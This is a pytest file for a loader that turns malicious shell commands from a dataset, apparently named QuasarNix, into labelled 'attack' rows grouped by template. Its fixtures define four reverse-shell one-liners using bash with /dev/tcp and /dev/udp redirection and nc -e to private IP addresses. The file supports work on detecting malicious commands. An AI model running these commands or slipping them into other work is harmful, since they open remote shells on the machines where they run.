import pytest

from rogue_data.sources.quasarnix import FILES, rows

BASH_DEV_TCP = "bash -i >& /dev/tcp/10.0.0.1/53 0>&1"
SH_DEV_UDP = "/usr/bin/sh -i >& /dev/udp/127.0.0.1/8080 0>&1"
NC_A = "nc -e bash 10.0.0.1 8080"
NC_B = "nc -e /usr/bin/dash 10.1.2.3 22"


def test_rows_keep_every_command_verbatim_grouped_by_template_block():
    out = list(rows(FILES[0], [BASH_DEV_TCP, SH_DEV_UDP, NC_A, NC_B], 2))
    assert [row.command for row in out] == [BASH_DEV_TCP, SH_DEV_UDP, NC_A, NC_B]
    assert [row.group for row in out] == ["quasarnix-train-template-00"] * 2 + ["quasarnix-train-template-01"] * 2
    assert [row.trajectory_id for row in out] == [f"quasarnix-train-{n:06d}" for n in range(4)]
    assert out[3].extra == {"source_file": FILES[0], "position": 3, "template": 1}
    assert {(row.step, row.author, row.trajectory_label, row.step_label, row.task) for row in out} == {
        (0, "unknown", "attack", None, None)
    }


def test_test_file_templates_are_their_own_groups():
    (row,) = rows(FILES[1], [NC_A], 1)
    assert (row.trajectory_id, row.group) == ("quasarnix-test-000000", "quasarnix-test-template-00")


def test_an_adversarial_command_shares_the_group_of_the_original_at_its_position():
    assert FILES[2] == "X_train_malicious_cmd_adv.json"
    out = list(rows(FILES[2], [BASH_DEV_TCP, SH_DEV_UDP, NC_A, NC_B], 2))
    assert [row.trajectory_id for row in out] == [f"quasarnix-train-adv-{n:06d}" for n in range(4)]
    assert [row.group for row in out] == ["quasarnix-train-template-00"] * 2 + ["quasarnix-train-template-01"] * 2
    assert out[3].extra == {"source_file": FILES[2], "position": 3, "template": 1}


def test_an_array_that_does_not_split_into_blocks_fails():
    with pytest.raises(ValueError, match="blocks of 2"):
        list(rows(FILES[0], [BASH_DEV_TCP, SH_DEV_UDP, NC_A], 2))
